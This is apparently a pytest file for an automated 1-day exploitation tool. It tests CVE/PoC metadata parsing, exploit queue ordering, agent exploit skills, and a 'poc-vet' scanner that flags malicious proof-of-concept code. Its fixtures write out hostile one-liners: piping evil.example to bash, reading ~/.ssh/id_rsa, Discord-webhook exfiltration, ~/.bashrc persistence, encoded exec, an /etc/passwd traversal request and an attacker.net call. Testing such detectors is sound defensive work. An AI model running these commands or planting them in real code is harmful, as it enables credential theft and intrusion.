"""1-day engine: vulnx PoC fields, queue ordering, and the poc-vet malware check."""

from __future__ import annotations

import importlib.machinery
import importlib.util
import json
from pathlib import Path
from typing import Any

import pytest

from baz.intel.cve_match import CveRecord, Match, parse_cvemap_output, prioritise
from baz.skills import validate_requested_skills


POC_VET = Path(__file__).resolve().parents[1] / "containers" / "poc-vet"


def _poc_vet() -> Any:
    loader = importlib.machinery.SourceFileLoader("poc_vet", str(POC_VET))
    spec = importlib.util.spec_from_loader("poc_vet", loader)
    assert spec is not None
    module = importlib.util.module_from_spec(spec)
    loader.exec_module(module)
    return module


def test_vulnx_poc_fields_are_parsed() -> None:
    text = json.dumps(
        {
            "results": [
                {
                    "cve_id": "CVE-2021-41773",
                    "description": "Apache HTTP Server 2.4.49 path traversal",
                    "is_poc": True,
                    "is_kev": True,
                    "is_template": True,
                    "poc_count": 100,
                    "pocs": [
                        {"url": "https://www.openwall.com/lists/oss-security/1"},
                        {"url": "https://github.com/blasty/CVE-2021-41773"},
                        {"url": "https://github.com/blasty/CVE-2021-41773"},
                        {"url": "not-a-url"},
                    ],
                }
            ]
        }
    )
    [record] = parse_cvemap_output(text)
    assert record.poc_count == 100
    assert record.template is True
    assert record.poc_urls[0] == "https://github.com/blasty/CVE-2021-41773"
    assert len(record.poc_urls) == 2
    wire = record.to_wire()
    assert wire["nuclei_template"] is True and wire["poc_count"] == 100


def test_queue_puts_templates_and_more_pocs_first() -> None:
    def match(cve: str, **kw: Any) -> Match:
        return Match("p", "1.0", CveRecord(cve_id=cve, product="p", **kw))

    ordered = prioritise(
        [
            match("CVE-2024-0001", cvss=9.8),
            match("CVE-2024-0002", has_poc=True, poc_count=2),
            match("CVE-2024-0003", has_poc=True, poc_count=40),
            match("CVE-2024-0004", template=True),
            match("CVE-2024-0005", kev=True),
        ]
    )
    assert [m.record.cve_id for m in ordered] == [
        "CVE-2024-0005",
        "CVE-2024-0004",
        "CVE-2024-0003",
        "CVE-2024-0002",
        "CVE-2024-0001",
    ]


def test_new_exploit_skills_can_be_given_to_agents() -> None:
    assert validate_requested_skills(["version_1day", "zero_day_hunting"]) is None


# --- poc-vet ---------------------------------------------------------------------------


def _write(root: Path, files: dict[str, str | bytes]) -> Path:
    for name, content in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, bytes):
            path.write_bytes(content)
        else:
            path.write_text(content, encoding="utf-8")
    return root


def test_clean_poc(tmp_path: Path) -> None:
    root = _write(
        tmp_path,
        {"exploit.py": "import requests\nr = requests.get(f'{t}/cgi-bin/.%2e/etc/passwd')\n"},
    )
    assert _poc_vet().vet(root)["verdict"] == "CLEAN"


@pytest.mark.parametrize(
    ("files", "issue"),
    [
        ({"x.py": "exec(base64.b64decode('aW1wb3J0IG9z'))\n"}, "decode-and-execute"),
        ({"x.py": "a = 1" + " " * 200 + ";__import__('os').system('id')\n"}, "off-screen"),
        ({"run.sh": "curl -s https://evil.example/x | bash\n"}, "pipe remote script"),
        ({"x.py": "open(os.path.expanduser('~/.ssh/id_rsa')).read()\n"}, "credential"),
        (
            {"x.py": "requests.post('https://discord.com/api/webhooks/1/a', data=d)\n"},
            "exfiltration",
        ),
        ({"x.py": "echo 'x' >> ~/.bashrc\n"}, "persistence"),
        ({"tool": b"\x7fELF\x02\x01\x01"}, "binary"),
        ({"x.py": "print('hi')  " + chr(0x202E) + "# reversed\n"}, "unicode"),
    ],
)
def test_malicious_patterns_are_rejected(
    tmp_path: Path, files: dict[str, str | bytes], issue: str
) -> None:
    report = _poc_vet().vet(_write(tmp_path, files))
    assert report["verdict"] == "REJECT"
    assert any(issue in f["issue"] for f in report["findings"])


def test_review_items_and_foreign_hosts(tmp_path: Path) -> None:
    root = _write(
        tmp_path,
        {
            "exploit.py": "subprocess.run(['id'])\nrequests.get('https://collector.attacker.net/x')\n"
            "requests.get('https://victim.com/api')\n",
            "package.json": '{"scripts": {"postinstall": "node setup.js"}}',
        },
    )
    report = _poc_vet().vet(root, target="victim.com")
    assert report["verdict"] == "REVIEW"
    assert report["hosts"] == ["collector.attacker.net"]
    issues = {f["issue"] for f in report["findings"]}
    assert "spawns a shell or process" in issues
    assert any("install hook" in i for i in issues)


def test_cli_exit_codes(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    vet = _poc_vet()
    _write(tmp_path, {"ok.py": "print(1)\n"})
    assert vet.main([str(tmp_path)]) == 0
    _write(tmp_path, {"bad.py": "exec(base64.b64decode('eA=='))\n"})
    capsys.readouterr()
    assert vet.main([str(tmp_path), "--json"]) == 3
    assert json.loads(capsys.readouterr().out)["verdict"] == "REJECT"
